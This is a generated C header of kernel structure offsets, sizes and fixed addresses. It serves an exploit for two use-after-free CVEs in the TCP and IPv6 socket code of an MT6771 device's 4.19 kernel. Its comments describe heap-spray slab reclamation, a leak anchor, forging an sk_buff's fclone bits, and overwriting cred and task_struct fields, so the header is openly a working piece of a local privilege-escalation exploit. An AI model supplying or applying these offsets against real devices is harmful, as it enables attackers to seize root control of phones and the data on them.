/*
 * zyb419_uar_offsets.h — UAR (CVE-2026-143204 / CVE-2026-143466)
 *   MT6771 / kernel 4.19.191 / B-slot (boot_b 实证) — 自动生成，勿手改
 *
 * 来源：linux-4.19.191 源码树 + boot_b IKCFG .config，kbuild 交叉编译 offsetof 提取器
 *       （uar_offs.c: char probe[1+offsetof] 技巧，readelf 读符号 size）
 * 交叉验证：cred.uid/securebits/cap_inheritable/security 4 项与 e 的 74 项表一致（ALL PASS）
 *
 * ★ 堆喷注意：sk_buff 走 skbuff_head_cache、tcp6_sock 走 "TCPv6" proto slab、
 *   cred 走 cred_jar、file 走 filp —— 全是专用 slab，占位必须同 slab 互喷，
 *   不能拿 msg_msg/pipe 等 kmalloc 对象直接占 UAF 槽位。
 */
#ifndef ZYB419_UAR_OFFSETS_H
#define ZYB419_UAR_OFFSETS_H

#define UAR_KIMAGE_TEXT_BASE   0xffffff8008080000UL
#define UAR_SOCK_DEF_READABLE  0xffffff8008c4f708UL  /* 泄露锚点（未 KASLR 时） */
#define UAR_DM_PAGE_OFFSET     0xffffff8000000000UL

/* ==== 143204: ofo UAF (sk_buff / tcp_sock) ==== */
#define UAR_OFF_SK_BUFF___NFCT                       0x70
#define UAR_OFF_SK_BUFF___SKB_REFDST                 0x58
#define UAR_OFF_SK_BUFF__CB                          0x28
#define UAR_OFF_SK_BUFF__DATA                        0xd8
#define UAR_OFF_SK_BUFF__DATA_LEN                    0x84
#define UAR_OFF_SK_BUFF__DESTRUCTOR                  0x60
#define UAR_OFF_SK_BUFF__DEV                         0x10
#define UAR_OFF_SK_BUFF__END                         0xcc
#define UAR_OFF_SK_BUFF__HDR_LEN                     0x8a
#define UAR_OFF_SK_BUFF__HEAD                        0xd0
#define UAR_OFF_SK_BUFF__HEADERS_END                 0xc8
#define UAR_OFF_SK_BUFF__HEADERS_START               0x90
#define UAR_OFF_SK_BUFF__INNER_MAC_HEADER            0xbe
#define UAR_OFF_SK_BUFF__INNER_NETWORK_HEADER        0xbc
#define UAR_OFF_SK_BUFF__INNER_PROTOCOL              0xb8
#define UAR_OFF_SK_BUFF__INNER_TRANSPORT_HEADER      0xba
#define UAR_OFF_SK_BUFF__LEN                         0x80
#define UAR_OFF_SK_BUFF__LIST                        0x0
#define UAR_OFF_SK_BUFF__MAC_HEADER                  0xc6
#define UAR_OFF_SK_BUFF__MAC_LEN                     0x88
#define UAR_OFF_SK_BUFF__MARK                        0xb4
#define UAR_OFF_SK_BUFF__NETWORK_HEADER              0xc4
#define UAR_OFF_SK_BUFF__NEXT                        0x0
#define UAR_OFF_SK_BUFF__PREV                        0x8
#define UAR_OFF_SK_BUFF__PROTOCOL                    0xc0
#define UAR_OFF_SK_BUFF__QUEUE_MAPPING               0x8c
/* CLONED_OFFSET()=offsetof(__cloned_offset) —— cloned:1,nohdr:1,fclone:2,
 * peeked:1,head_frag:1,xmit_more:1,pfmemalloc:1 位域所在字节（readelf 实证
 * size=143→off=142=0x8e）。fclone=SKB_FCLONE_CLONE(2) 编码 = 字节 bit2-3=2
 * → 0x08；fake 场景该字节被 user_ns 指针 byte6=0xff 覆盖 → fclone=3 走
 * kfree_skbmem default/CLONE 分支（container_of skb2）。 */
#define UAR_OFF_SK_BUFF___CLONED_OFFSET              0x8e
#define UAR_OFF_SK_BUFF__RBNODE                      0x0
#define UAR_OFF_SK_BUFF__SK                          0x18
#define UAR_OFF_SK_BUFF__TAIL                        0xc8
#define UAR_OFF_SK_BUFF__TRANSPORT_HEADER            0xc2
#define UAR_OFF_SK_BUFF__TRUESIZE                    0xe0
#define UAR_OFF_SK_BUFF__TSTAMP                      0x20
#define UAR_OFF_SK_BUFF__USERS                       0xe4
#define UAR_OFF_SK_BUFF__VLAN_PROTO                  0xa8
#define UAR_OFF_SK_BUFF__VLAN_TCI                    0xaa
#define UAR_OFF_SKB_SHARED_INFO__DATAREF             0x20
#define UAR_OFF_SKB_SHARED_INFO__DESTRUCTOR_ARG      0x28
#define UAR_OFF_SKB_SHARED_INFO__FRAG_LIST           0x8
#define UAR_OFF_SKB_SHARED_INFO__GSO_SEGS            0x6
#define UAR_OFF_SKB_SHARED_INFO__GSO_SIZE            0x4
#define UAR_OFF_SKB_SHARED_INFO__GSO_TYPE            0x18
#define UAR_OFF_SKB_SHARED_INFO__HWTSTAMPS           0x10
#define UAR_OFF_SKB_SHARED_INFO__NR_FRAGS            0x2
#define UAR_OFF_SKB_SHARED_INFO__TSKEY               0x1c
#define UAR_OFF_SKB_SHARED_INFO__TX_FLAGS            0x3
#define UAR_OFF_TCP_SKB_CB__ACK_SEQ                  0x10
#define UAR_OFF_TCP_SKB_CB__END_SEQ                  0x4
#define UAR_OFF_TCP_SKB_CB__IP_DSFIELD               0xe
#define UAR_OFF_TCP_SKB_CB__SACKED                   0xd
#define UAR_OFF_TCP_SKB_CB__SEQ                      0x0
#define UAR_OFF_TCP_SKB_CB__TCP_FLAGS                0xc
#define UAR_OFF_TCP_SKB_CB__TCP_TW_ISN               0x8
#define UAR_OFF_TCP_SOCK__BYTES_ACKED                0x568
#define UAR_OFF_TCP_SOCK__BYTES_RECEIVED             0x538
#define UAR_OFF_TCP_SOCK__COPIED_SEQ                 0x54c
#define UAR_OFF_TCP_SOCK__DATA_SEGS_IN               0x544
#define UAR_OFF_TCP_SOCK__DATA_SEGS_OUT              0x55c
#define UAR_OFF_TCP_SOCK__FASTOPEN_RSK               0x838
#define UAR_OFF_TCP_SOCK__HIGHEST_SACK               0x7b8
#define UAR_OFF_TCP_SOCK__INET_CONN                  0x0
#define UAR_OFF_TCP_SOCK__LOST_CNT_HINT              0x7c0
#define UAR_OFF_TCP_SOCK__LOST_SKB_HINT              0x750
#define UAR_OFF_TCP_SOCK__LSNDTIME                   0x580
#define UAR_OFF_TCP_SOCK__MAX_WINDOW                 0x5b8
#define UAR_OFF_TCP_SOCK__MSS_CACHE                  0x5bc
#define UAR_OFF_TCP_SOCK__MTU_INFO                   0x828
#define UAR_OFF_TCP_SOCK__OOO_LAST_SKB               0x768
#define UAR_OFF_TCP_SOCK__OUT_OF_ORDER_QUEUE         0x760
#define UAR_OFF_TCP_SOCK__RCV_NXT                    0x548
#define UAR_OFF_TCP_SOCK__RCV_RTT_EST                0x800
#define UAR_OFF_TCP_SOCK__RCV_TSTAMP                 0x57c
#define UAR_OFF_TCP_SOCK__RCV_WND                    0x6b8
#define UAR_OFF_TCP_SOCK__RCV_WUP                    0x550
#define UAR_OFF_TCP_SOCK__RCVQ_SPACE                 0x810
#define UAR_OFF_TCP_SOCK__RETRANS_STAMP              0x7cc
#define UAR_OFF_TCP_SOCK__RETRANSMIT_SKB_HINT        0x758
#define UAR_OFF_TCP_SOCK__RX_OPT                     0x654
#define UAR_OFF_TCP_SOCK__SEGS_IN                    0x540
#define UAR_OFF_TCP_SOCK__SEGS_OUT                   0x558
#define UAR_OFF_TCP_SOCK__SND_CWND                   0x670
#define UAR_OFF_TCP_SOCK__SND_CWND_CLAMP             0x678
#define UAR_OFF_TCP_SOCK__SND_CWND_CNT               0x674
#define UAR_OFF_TCP_SOCK__SND_CWND_STAMP             0x680
#define UAR_OFF_TCP_SOCK__SND_CWND_USED              0x67c
#define UAR_OFF_TCP_SOCK__SND_NXT                    0x554
#define UAR_OFF_TCP_SOCK__SND_SML                    0x578
#define UAR_OFF_TCP_SOCK__SND_SSTHRESH               0x66c
#define UAR_OFF_TCP_SOCK__SND_UNA                    0x574
#define UAR_OFF_TCP_SOCK__SND_WL1                    0x5b0
#define UAR_OFF_TCP_SOCK__SND_WND                    0x5b4
#define UAR_OFF_TCP_SOCK__TOTAL_RETRANS              0x7e0
#define UAR_OFF_TCP_SOCK__TSOFFSET                   0x58c
#define UAR_OFF_TCP_SOCK__UNDO_MARKER                0x7d0
#define UAR_OFF_TCP_SOCK__UNDO_RETRANS               0x7d4
#define UAR_OFF_TCP_SOCK__URG_DATA                   0x644
#define UAR_OFF_TCP_SOCK__URG_SEQ                    0x7e4
#define UAR_OFF_TCP_SOCK__WINDOW_CLAMP               0x5c0
#define UAR_OFF_TCP_SOCK__WRITE_SEQ                  0x6bc

/* ==== 143466: pinet6 UAF (inet_sock / ipv6_pinfo / tcp6_sock) ==== */
#define UAR_OFF_INET_SOCK__CMSG_FLAGS                0x2de
#define UAR_OFF_INET_SOCK__CONVERT_CSUM              0x2fb
#define UAR_OFF_INET_SOCK__CORK                      0x310
#define UAR_OFF_INET_SOCK__INET_ID                   0x2e2
#define UAR_OFF_INET_SOCK__INET_OPT                  0x2e8
#define UAR_OFF_INET_SOCK__INET_SADDR                0x2d8
#define UAR_OFF_INET_SOCK__INET_SPORT                0x2e0
#define UAR_OFF_INET_SOCK__MC_ADDR                   0x304
#define UAR_OFF_INET_SOCK__MC_INDEX                  0x300
#define UAR_OFF_INET_SOCK__MC_LIST                   0x308
#define UAR_OFF_INET_SOCK__MC_TTL                    0x2f6
#define UAR_OFF_INET_SOCK__MIN_TTL                   0x2f5
#define UAR_OFF_INET_SOCK__PINET6                    0x2d0
#define UAR_OFF_INET_SOCK__PMTUDISC                  0x2f7
#define UAR_OFF_INET_SOCK__RCV_TOS                   0x2fa
#define UAR_OFF_INET_SOCK__RX_DST_IFINDEX            0x2f0
#define UAR_OFF_INET_SOCK__SK                        0x0
#define UAR_OFF_INET_SOCK__TOS                       0x2f4
#define UAR_OFF_INET_SOCK__UC_INDEX                  0x2fc
#define UAR_OFF_INET_SOCK__UC_TTL                    0x2dc
#define UAR_OFF_IPV6_PINFO__CORK                     0x90
#define UAR_OFF_IPV6_PINFO__DADDR_CACHE              0x28
#define UAR_OFF_IPV6_PINFO__DST_COOKIE               0x58
#define UAR_OFF_IPV6_PINFO__FLOW_LABEL               0x38
#define UAR_OFF_IPV6_PINFO__FRAG_SIZE                0x3c
#define UAR_OFF_IPV6_PINFO__IPV6_AC_LIST             0x68
#define UAR_OFF_IPV6_PINFO__IPV6_FL_LIST             0x70
#define UAR_OFF_IPV6_PINFO__IPV6_MC_LIST             0x60
#define UAR_OFF_IPV6_PINFO__MCAST_OIF                0x48
#define UAR_OFF_IPV6_PINFO__MIN_HOPCOUNT             0x50
#define UAR_OFF_IPV6_PINFO__OPT                      0x78
#define UAR_OFF_IPV6_PINFO__PKTOPTIONS               0x80
#define UAR_OFF_IPV6_PINFO__RCV_FLOWINFO             0x54
#define UAR_OFF_IPV6_PINFO__RX_DST_COOKIE            0x5c
#define UAR_OFF_IPV6_PINFO__RXOPT                    0x4c
#define UAR_OFF_IPV6_PINFO__RXPMTU                   0x88
#define UAR_OFF_IPV6_PINFO__SADDR                    0x0
#define UAR_OFF_IPV6_PINFO__SADDR_CACHE              0x30
#define UAR_OFF_IPV6_PINFO__STICKY_PKTINFO           0x10
#define UAR_OFF_IPV6_PINFO__TCLASS                   0x51
#define UAR_OFF_IPV6_PINFO__UCAST_OIF                0x44
#define UAR_OFF_TCP6_SOCK__INET6                     0x848
#define UAR_OFF_TCP6_SOCK__TCP                       0x0

/* ==== sock / sock_common (leak + trigger) ==== */
#define UAR_OFF_SOCK__SK_ACK_BACKLOG                 0x220
#define UAR_OFF_SOCK__SK_BACKLOG                     0xe0
#define UAR_OFF_SOCK__SK_BACKLOG_RCV                 0x2a8
#define UAR_OFF_SOCK__SK_CALLBACK_LOCK               0x210
#define UAR_OFF_SOCK__SK_CGRP_DATA                   0x278
#define UAR_OFF_SOCK__SK_DATA_READY                  0x290
#define UAR_OFF_SOCK__SK_DESTRUCT                    0x2b0
#define UAR_OFF_SOCK__SK_DROPS                       0xa8
#define UAR_OFF_SOCK__SK_DST_CACHE                   0x130
#define UAR_OFF_SOCK__SK_DST_PENDING_CONFIRM         0x178
#define UAR_OFF_SOCK__SK_ERR                         0x218
#define UAR_OFF_SOCK__SK_ERR_SOFT                    0x21c
#define UAR_OFF_SOCK__SK_ERROR_QUEUE                 0xb0
#define UAR_OFF_SOCK__SK_ERROR_REPORT                0x2a0
#define UAR_OFF_SOCK__SK_FILTER                      0x108
#define UAR_OFF_SOCK__SK_FORWARD_ALLOC               0xf8
#define UAR_OFF_SOCK__SK_FRAG                        0x1c0
#define UAR_OFF_SOCK__SK_LINGERTIME                  0x200
#define UAR_OFF_SOCK__SK_LL_USEC                     0xfc
#define UAR_OFF_SOCK__SK_LOCK                        0x88
#define UAR_OFF_SOCK__SK_MARK                        0x1b4
#define UAR_OFF_SOCK__SK_MAX_ACK_BACKLOG             0x224
#define UAR_OFF_SOCK__SK_MAX_PACING_RATE             0x1bc
#define UAR_OFF_SOCK__SK_MEMCG                       0x280
#define UAR_OFF_SOCK__SK_NAPI_ID                     0x100
#define UAR_OFF_SOCK__SK_OMEM_ALLOC                  0x138
#define UAR_OFF_SOCK__SK_PACING_RATE                 0x1b8
#define UAR_OFF_SOCK__SK_PEEK_OFF                    0x170
#define UAR_OFF_SOCK__SK_POLICY                      0x118
#define UAR_OFF_SOCK__SK_PRIORITY                    0x1b0
#define UAR_OFF_SOCK__SK_RCVBUF                      0x104
#define UAR_OFF_SOCK__SK_RCVTIMEO                    0x240
#define UAR_OFF_SOCK__SK_RECEIVE_QUEUE               0xc8
#define UAR_OFF_SOCK__SK_REUSEPORT_CB                0x2b8
#define UAR_OFF_SOCK__SK_RX_DST                      0x128
#define UAR_OFF_SOCK__SK_RXHASH                      0x84
#define UAR_OFF_SOCK__SK_SECURITY                    0x270
#define UAR_OFF_SOCK__SK_SEND_HEAD                   0x150
#define UAR_OFF_SOCK__SK_SNDBUF                      0x13c
#define UAR_OFF_SOCK__SK_SNDTIMEO                    0x180
#define UAR_OFF_SOCK__SK_SOCKET                      0x260
#define UAR_OFF_SOCK__SK_STAMP                       0x248
#define UAR_OFF_SOCK__SK_TIMER                       0x188
#define UAR_OFF_SOCK__SK_TSFLAGS                     0x250
#define UAR_OFF_SOCK__SK_TSKEY                       0x254
#define UAR_OFF_SOCK__SK_UID                         0x228
#define UAR_OFF_SOCK__SK_USER_DATA                   0x268
#define UAR_OFF_SOCK__SK_WMEM_ALLOC                  0x144
#define UAR_OFF_SOCK__SK_WQ                          0x110
#define UAR_OFF_SOCK__SK_WRITE_PENDING               0x174
#define UAR_OFF_SOCK__SK_WRITE_SPACE                 0x298
#define UAR_OFF_SOCK_COMMON__SKC_ADDRPAIR            0x0
#define UAR_OFF_SOCK_COMMON__SKC_BIND_NODE           0x18
#define UAR_OFF_SOCK_COMMON__SKC_BOUND_DEV_IF        0x14
#define UAR_OFF_SOCK_COMMON__SKC_COOKIE              0x58
#define UAR_OFF_SOCK_COMMON__SKC_DADDR               0x0
#define UAR_OFF_SOCK_COMMON__SKC_DPORT               0xc
#define UAR_OFF_SOCK_COMMON__SKC_FAMILY              0x10
#define UAR_OFF_SOCK_COMMON__SKC_FLAGS               0x60
#define UAR_OFF_SOCK_COMMON__SKC_HASH                0x8
#define UAR_OFF_SOCK_COMMON__SKC_INCOMING_CPU        0x7c
#define UAR_OFF_SOCK_COMMON__SKC_LISTENER            0x60
#define UAR_OFF_SOCK_COMMON__SKC_NET                 0x30
#define UAR_OFF_SOCK_COMMON__SKC_NUM                 0xe
#define UAR_OFF_SOCK_COMMON__SKC_PORTPAIR            0xc
#define UAR_OFF_SOCK_COMMON__SKC_PROT                0x28
#define UAR_OFF_SOCK_COMMON__SKC_RCV_SADDR           0x4
#define UAR_OFF_SOCK_COMMON__SKC_RCV_WND             0x7c
#define UAR_OFF_SOCK_COMMON__SKC_RXHASH              0x84
#define UAR_OFF_SOCK_COMMON__SKC_STATE               0x12
#define UAR_OFF_SOCK_COMMON__SKC_TW_DR               0x60
#define UAR_OFF_SOCK_COMMON__SKC_TW_RCV_NXT          0x7c
#define UAR_OFF_SOCK_COMMON__SKC_V6_DADDR            0x38
#define UAR_OFF_SOCK_COMMON__SKC_V6_RCV_SADDR        0x48

/* ==== request_sock family (trigger path) ==== */
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_ACCEPT_QUEUE 0x398
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_ACK       0x498
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_AF_OPS    0x458
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_BACKOFF   0x493
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_BIND_HASH 0x3e8
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_CA_OPS    0x450
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_DELACK_TIMER 0x420
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_EXT_HDR_LEN 0x496
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_MTUP      0x4b0
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_PENDING   0x492
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_PMTU_COOKIE 0x44c
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_PROBES_OUT 0x495
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_RETRANSMIT_TIMER 0x3f8
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_RETRANSMITS 0x491
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_RTO       0x448
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_TIMEOUT   0x3f0
#define UAR_OFF_INET_CONNECTION_SOCK__ICSK_USER_TIMEOUT 0x4c4
#define UAR_OFF_INET_REQUEST_SOCK__IPV6_OPT          0xe8
#define UAR_OFF_INET_REQUEST_SOCK__IR_MARK           0xe4
#define UAR_OFF_INET_REQUEST_SOCK__IREQ_OPT          0xe8
#define UAR_OFF_INET_REQUEST_SOCK__PKTOPTS           0xf0
#define UAR_OFF_INET_REQUEST_SOCK__REQ               0x0
#define UAR_OFF_REQUEST_SOCK____REQ_COMMON           0x0
#define UAR_OFF_REQUEST_SOCK__DL_NEXT                0x88
#define UAR_OFF_REQUEST_SOCK__MSS                    0x90
#define UAR_OFF_REQUEST_SOCK__NUM_RETRANS            0x92
#define UAR_OFF_REQUEST_SOCK__PEER_SECID             0xdc
#define UAR_OFF_REQUEST_SOCK__RSK_OPS                0xc0
#define UAR_OFF_REQUEST_SOCK__RSK_TIMER              0x98
#define UAR_OFF_REQUEST_SOCK__SAVED_SYN              0xd0
#define UAR_OFF_REQUEST_SOCK__SECID                  0xd8
#define UAR_OFF_REQUEST_SOCK__SK                     0xc8
#define UAR_OFF_REQUEST_SOCK__TS_RECENT              0x94
#define UAR_OFF_TCP_REQUEST_SOCK__AF_SPECIFIC        0xf8
#define UAR_OFF_TCP_REQUEST_SOCK__LAST_OOW_ACK_TIME  0x11c
#define UAR_OFF_TCP_REQUEST_SOCK__RCV_ISN            0x110
#define UAR_OFF_TCP_REQUEST_SOCK__RCV_NXT            0x120
#define UAR_OFF_TCP_REQUEST_SOCK__REQ                0x0
#define UAR_OFF_TCP_REQUEST_SOCK__SNT_ISN            0x114
#define UAR_OFF_TCP_REQUEST_SOCK__SNT_SYNACK         0x100
#define UAR_OFF_TCP_REQUEST_SOCK__TFO_LISTENER       0x108
#define UAR_OFF_TCP_REQUEST_SOCK__TS_OFF             0x118
#define UAR_OFF_TCP_REQUEST_SOCK__TXHASH             0x10c

/* ==== cred (landing) ==== */
#define UAR_OFF_CRED__CAP_AMBIENT                    0x48
#define UAR_OFF_CRED__CAP_BSET                       0x40
#define UAR_OFF_CRED__CAP_EFFECTIVE                  0x38
#define UAR_OFF_CRED__CAP_INHERITABLE                0x28
#define UAR_OFF_CRED__CAP_PERMITTED                  0x30
#define UAR_OFF_CRED__EGID                           0x18
#define UAR_OFF_CRED__EUID                           0x14
#define UAR_OFF_CRED__FSGID                          0x20
#define UAR_OFF_CRED__FSUID                          0x1c
#define UAR_OFF_CRED__GID                            0x8
#define UAR_OFF_CRED__GROUP_INFO                     0x90
#define UAR_OFF_CRED__JIT_KEYRING                    0x50
#define UAR_OFF_CRED__PROCESS_KEYRING                0x60
#define UAR_OFF_CRED__REQUEST_KEY_AUTH               0x70
#define UAR_OFF_CRED__SECUREBITS                     0x24
#define UAR_OFF_CRED__SECURITY                       0x78
#define UAR_OFF_CRED__SESSION_KEYRING                0x58
#define UAR_OFF_CRED__SGID                           0x10
#define UAR_OFF_CRED__SUID                           0xc
#define UAR_OFF_CRED__THREAD_KEYRING                 0x68
#define UAR_OFF_CRED__UID                            0x4
#define UAR_OFF_CRED__USAGE                          0x0
#define UAR_OFF_CRED__USER                           0x80
#define UAR_OFF_CRED__USER_NS                        0x88

/* ==== task_struct (cred locate) ==== */
#define UAR_OFF_TASK_STRUCT__COMM                    0x6a8
#define UAR_OFF_TASK_STRUCT__CRED                    0x6a0
#define UAR_OFF_TASK_STRUCT__PID                     0x500
#define UAR_OFF_TASK_STRUCT__REAL_CRED               0x698
#define UAR_OFF_TASK_STRUCT__TASKS                   0x400
#define UAR_OFF_TASK_STRUCT__TGID                    0x504

/* ==== primitives (pipe/msg/bpf) ==== */
#define UAR_OFF_BPF_PROG__AUX                        0x20
#define UAR_OFF_BPF_PROG__BPF_FUNC                   0x30
#define UAR_OFF_BPF_PROG__INSNSI                     0x38
#define UAR_OFF_BPF_PROG__JITED_LEN                  0x10
#define UAR_OFF_BPF_PROG__LEN                        0xc
#define UAR_OFF_BPF_PROG__PAGES                      0x0
#define UAR_OFF_MSG_MSG__M_LIST                      0x0
#define UAR_OFF_MSG_MSG__M_TS                        0x18
#define UAR_OFF_MSG_MSG__M_TYPE                      0x10
#define UAR_OFF_MSG_MSG__NEXT                        0x20
#define UAR_OFF_MSG_MSG__SECURITY                    0x28
#define UAR_OFF_PIPE_BUFFER__FLAGS                   0x18
#define UAR_OFF_PIPE_BUFFER__LEN                     0xc
#define UAR_OFF_PIPE_BUFFER__OFFSET                  0x8
#define UAR_OFF_PIPE_BUFFER__OPS                     0x10
#define UAR_OFF_PIPE_BUFFER__PAGE                    0x0
#define UAR_OFF_PIPE_BUFFER__PRIVATE                 0x20
#define UAR_OFF_PIPE_INODE_INFO__BUFFERS             0x40
#define UAR_OFF_PIPE_INODE_INFO__BUFS                0x78
#define UAR_OFF_PIPE_INODE_INFO__CURBUF              0x3c
#define UAR_OFF_PIPE_INODE_INFO__FILES               0x4c
#define UAR_OFF_PIPE_INODE_INFO__MUTEX               0x0
#define UAR_OFF_PIPE_INODE_INFO__NRBUFS              0x38
#define UAR_OFF_PIPE_INODE_INFO__R_COUNTER           0x54
#define UAR_OFF_PIPE_INODE_INFO__READERS             0x44
#define UAR_OFF_PIPE_INODE_INFO__W_COUNTER           0x58
#define UAR_OFF_PIPE_INODE_INFO__WAIT                0x20
#define UAR_OFF_PIPE_INODE_INFO__WAITING_WRITERS     0x50
#define UAR_OFF_PIPE_INODE_INFO__WRITERS             0x48
#define UAR_OFF_SK_FILTER__PROG                      0x18
#define UAR_OFF_SK_FILTER__REFCNT                    0x0
#define UAR_OFF_SOCK_FPROG__FILTER                   0x8
#define UAR_OFF_SOCK_FPROG__LEN                      0x0

/* ==== socket/file chain (landing) ==== */
#define UAR_OFF_FILE__F_COUNT                        0x38
#define UAR_OFF_FILE__F_CRED                         0x90
#define UAR_OFF_FILE__F_FLAGS                        0x40
#define UAR_OFF_FILE__F_INODE                        0x20
#define UAR_OFF_FILE__F_MODE                         0x44
#define UAR_OFF_FILE__F_OP                           0x28
#define UAR_OFF_FILE__F_PATH                         0x10
#define UAR_OFF_FILE__F_POS                          0x68
#define UAR_OFF_FILE__F_SECURITY                     0xc0
#define UAR_OFF_FILE__F_VERSION                      0xb8
#define UAR_OFF_FILE__PRIVATE_DATA                   0xc8
#define UAR_OFF_SOCKET__FILE                         0x18
#define UAR_OFF_SOCKET__FLAGS                        0x8
#define UAR_OFF_SOCKET__OPS                          0x28
#define UAR_OFF_SOCKET__SK                           0x20
#define UAR_OFF_SOCKET__STATE                        0x0
#define UAR_OFF_SOCKET__TYPE                         0x4
#define UAR_OFF_SOCKET_ALLOC__SOCKET                 0x0
#define UAR_OFF_SOCKET_ALLOC__VFS_INODE              0x30

/* ==== misc ==== */
#define UAR_OFF_REQUEST_SOCK_QUEUE__FASTOPENQ        0x28
#define UAR_OFF_REQUEST_SOCK_QUEUE__QLEN             0xc
#define UAR_OFF_REQUEST_SOCK_QUEUE__RSKQ_ACCEPT_HEAD 0x18
#define UAR_OFF_REQUEST_SOCK_QUEUE__RSKQ_ACCEPT_TAIL 0x20
#define UAR_OFF_REQUEST_SOCK_QUEUE__RSKQ_DEFER_ACCEPT 0x4
#define UAR_OFF_REQUEST_SOCK_QUEUE__RSKQ_LOCK        0x0
#define UAR_OFF_REQUEST_SOCK_QUEUE__SYNFLOOD_WARNED  0x8
#define UAR_OFF_REQUEST_SOCK_QUEUE__YOUNG            0x10
#define UAR_SZ_BPF_PROG                              0x38  /* 56 B */
#define UAR_SZ_CRED                                  0xa8  /* 168 B */
#define UAR_SZ_FILE                                  0x100  /* 256 B */
#define UAR_SZ_INET_CONNECTION_SOCK                  0x530  /* 1328 B */
#define UAR_SZ_INET_REQUEST_SOCK                     0xf8  /* 248 B */
#define UAR_SZ_INET_SOCK                             0x398  /* 920 B */
#define UAR_SZ_IPV6_PINFO                            0xa0  /* 160 B */
#define UAR_SZ_MSG_MSG                               0x30  /* 48 B */
#define UAR_SZ_PIPE_BUFFER                           0x28  /* 40 B */
#define UAR_SZ_PIPE_INODE_INFO                       0x88  /* 136 B */
#define UAR_SZ_REQUEST_SOCK                          0xe0  /* 224 B */
#define UAR_SZ_REQUEST_SOCK_QUEUE                    0x50  /* 80 B */
#define UAR_SZ_SK_BUFF                               0xe8  /* 232 B */
#define UAR_SZ_SK_BUFF_DATA_T                        0x4  /* 4 B */
#define UAR_SZ_SK_FILTER                             0x20  /* 32 B */
#define UAR_SZ_SKB_SHARED_INFO                       0x140  /* 320 B */
#define UAR_SZ_SOCK                                  0x2d0  /* 720 B */
#define UAR_SZ_SOCK_COMMON                           0x88  /* 136 B */
#define UAR_SZ_SOCK_FPROG                            0x10  /* 16 B */
#define UAR_SZ_SOCKET                                0x30  /* 48 B */
#define UAR_SZ_SOCKET_ALLOC                          0x288  /* 648 B */
#define UAR_SZ_TCP6_SOCK                             0x8e8  /* 2280 B */
#define UAR_SZ_TCP_REQUEST_SOCK                      0x128  /* 296 B */
#define UAR_SZ_TCP_SKB_CB                            0x30  /* 48 B */
#define UAR_SZ_TCP_SOCK                              0x848  /* 2120 B */

/* ==== bitfields (不可 offsetof，记录包含字节/位) ==== */
/* [sock_common] skc_reuse:4/skc_reuseport:1/skc_ipv6only:1/skc_net_refcnt:1 在 skc_family+2 字节 */
/* [sock] sk_padding:1..sk_type:16 在 sk_lingertime 前的 32bit 单元 */
/* [request_sock] cookie_ts:1/num_timeout:7 紧跟 num_retrans */
/* [inet_request_sock] snd_wscale:4..smc_ok:1 在 req 之后 u16 */
/* [inet_sock] recverr:1..defer_connect:1 在 pmtudisc 后两字节 */
/* [ipv6_pinfo] hop_limit:9 / mcast_hops:9 / recverr..autoflowlabel_set 块 */
/* [tcp_skb_cb] txstamp_ack:1,eor:1,has_rxtstamp:1 在 ip_dsfield 后字节 */

#endif /* ZYB419_UAR_OFFSETS_H */
